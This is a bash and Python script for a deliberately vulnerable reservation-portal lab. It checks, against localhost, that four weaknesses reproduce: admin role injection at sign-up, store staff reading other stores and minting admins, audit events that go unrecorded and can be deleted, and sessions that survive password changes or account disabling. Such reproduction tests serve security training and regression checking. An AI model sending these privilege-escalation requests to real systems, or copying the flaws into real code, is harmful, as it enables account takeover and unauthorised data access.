#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの層の弱点が実際に成立することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる（修正済みの構成に当てると失敗する）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21000}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-reserve-portal-lab" and d.get("stores")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-reserve-portal-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

# DB の確認はこのリポジトリの Compose プロジェクトの db コンテナに限る（存在しなければ止まる）
if [[ -z "$(docker compose ps -q db)" || -z "$(docker compose ps -q api)" ]]; then
  echo "ERROR: db/api containers of this compose project are not running" >&2
  exit 1
fi

python3 - <<'PY'
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request
import uuid

BASE = os.environ["BASE_URL"]
RUN = uuid.uuid4().hex[:10]


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


def call(method, path, token=None, body=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw = r.read().decode("utf-8", "replace")
            status = r.status
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        status = e.code
    try:
        return status, json.loads(raw)
    except ValueError:
        return status, raw


def psql(query):
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_reserve", "-t", "-A", "-c", query],
        capture_output=True, text=True, timeout=30,
    )
    if p.returncode != 0:
        fail("psql failed: " + p.stderr.strip())
    return p.stdout.strip()


def codes(obj):
    if not isinstance(obj, dict):
        return []
    return sorted(x.get("reservation_code") for x in obj.get("items", []) if isinstance(x, dict))


ALL_CODES = ["RSV-1001", "RSV-1002", "RSV-2001", "RSV-2002", "RSV-3001", "RSV-3002"]
events_before = psql("SELECT count(*) FROM lab_security_events")
if not events_before.isdigit():
    fail("could not count lab_security_events: %r" % events_before)

print("=== [1] Code layer: role injected into self sign-up input ===")
email = "lab-rogue-%s@example.invalid" % RUN
pw = "rogue-pass-%s" % RUN
st, body = call("POST", "/api/signup", body={
    "full_name": "架空 侵入者", "email": email, "phone": "090-0000-0099", "password": pw, "role": "platform_admin",
})
if st != 201 or not isinstance(body, dict) or body.get("role") != "platform_admin":
    fail("expected self sign-up with role=platform_admin to create an admin account, got %s %r" % (st, body))
st, body = call("POST", "/api/login", body={"email": email, "password": pw})
if st != 200 or not isinstance(body, dict) or not body.get("token"):
    fail("login as injected admin failed: %s %r" % (st, body))
rogue_token = body["token"]
st, body = call("GET", "/api/admin/reservations", token=rogue_token)
if st != 200 or codes(body) != ALL_CODES:
    fail("injected admin could not read all stores: %s %r" % (st, codes(body)))
st, body = call("POST", "/api/signup", body={"full_name": "x" * 300, "email": "not-an-email-%s" % RUN, "phone": "abc", "password": "p"})
if st != 201:
    fail("expected malformed sign-up input to be accepted on main, got %s %r" % (st, body))
print("REPRODUCED [1]: self sign-up accepted role=platform_admin and malformed input; the new admin read all 6 reservations of 3 stores.")

print("=== [2] Privilege layer: store staff is not scoped to own store and can mint admins ===")
st, body = call("GET", "/api/admin/reservations", token="tok_lab_staff_store1")
if st != 200 or codes(body) != ALL_CODES:
    fail("expected store-1 staff to read all stores without store_id: %s %r" % (st, codes(body)))
st, body = call("GET", "/api/admin/reservations?store_id=2", token="tok_lab_staff_store1")
if st != 200 or codes(body) != ["RSV-2001", "RSV-2002"]:
    fail("expected store-1 staff to read store 2: %s %r" % (st, codes(body)))
minted = "lab-minted-%s@example.invalid" % RUN
st, body = call("POST", "/api/admin/accounts", token="tok_lab_staff_store1", body={
    "full_name": "架空 追加管理者", "email": minted, "phone": "090-0000-0098", "password": "minted-pass-%s" % RUN,
    "role": "platform_admin",
})
if st != 201 or not isinstance(body, dict) or body.get("role") != "platform_admin":
    fail("expected store staff to create a platform_admin account: %s %r" % (st, body))
print("REPRODUCED [2]: store-1 staff read stores 2/3 and created a platform_admin account.")

print("=== [3] Monitoring layer: nothing is recorded and the app role can erase records ===")
events_after = psql("SELECT count(*) FROM lab_security_events")
if events_after != events_before:
    fail("expected no new security events on main (before=%s after=%s)" % (events_before, events_after))
probe = r'''
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    conn.execute("DELETE FROM lab_security_events")
    conn.rollback()
print("DELETE_ALLOWED")
'''
p = subprocess.run(["docker", "compose", "exec", "-T", "api", "python3", "-c", probe], capture_output=True, text=True, timeout=30)
if p.returncode != 0 or "DELETE_ALLOWED" not in p.stdout:
    fail("expected app DB role to be able to delete security events on main: rc=%s %s" % (p.returncode, p.stderr.strip()[-300:]))
print("REPRODUCED [3]: 0 security events recorded for admin creation and bulk reads; app role can DELETE lab_security_events.")

print("=== [4] Operations layer: password change / disable do not revoke sessions ===")
st, body = call("GET", "/api/me", token="tok_lab_stale_session_a")
if st != 200 or not isinstance(body, dict) or body.get("role") != "platform_admin":
    fail("expected session issued before password change to stay valid: %s %r" % (st, body))
st, body = call("GET", "/api/me", token="tok_lab_disabled_session_b")
if st != 200 or not isinstance(body, dict) or body.get("role") != "platform_admin":
    fail("expected session of disabled account to stay valid: %s %r" % (st, body))
st, body = call("POST", "/api/login", body={"email": "lab-temp-admin-b@example.invalid", "password": "demo-tempb-pass-002"})
if st != 200:
    fail("expected disabled account to still log in on main: %s %r" % (st, body))
email4 = "lab-l4-%s@example.invalid" % RUN
old_pw, new_pw = "old-pass-%s" % RUN, "new-pass-%s" % RUN
st, body = call("POST", "/api/signup", body={"full_name": "架空 予約者", "email": email4, "phone": "090-0000-0097", "password": old_pw})
if st != 201:
    fail("normal sign-up failed: %s %r" % (st, body))
st, body = call("POST", "/api/login", body={"email": email4, "password": old_pw})
if st != 200:
    fail("login failed: %s %r" % (st, body))
t_old = body["token"]
st, body = call("POST", "/api/me/password", token=t_old, body={"current_password": old_pw, "new_password": new_pw})
if st != 200:
    fail("password change failed: %s %r" % (st, body))
st, body = call("GET", "/api/me", token=t_old)
if st != 200:
    fail("expected pre-change token to stay valid on main: %s %r" % (st, body))
print("REPRODUCED [4]: stale session (A), disabled account session (B), and pre-change token all still accepted.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
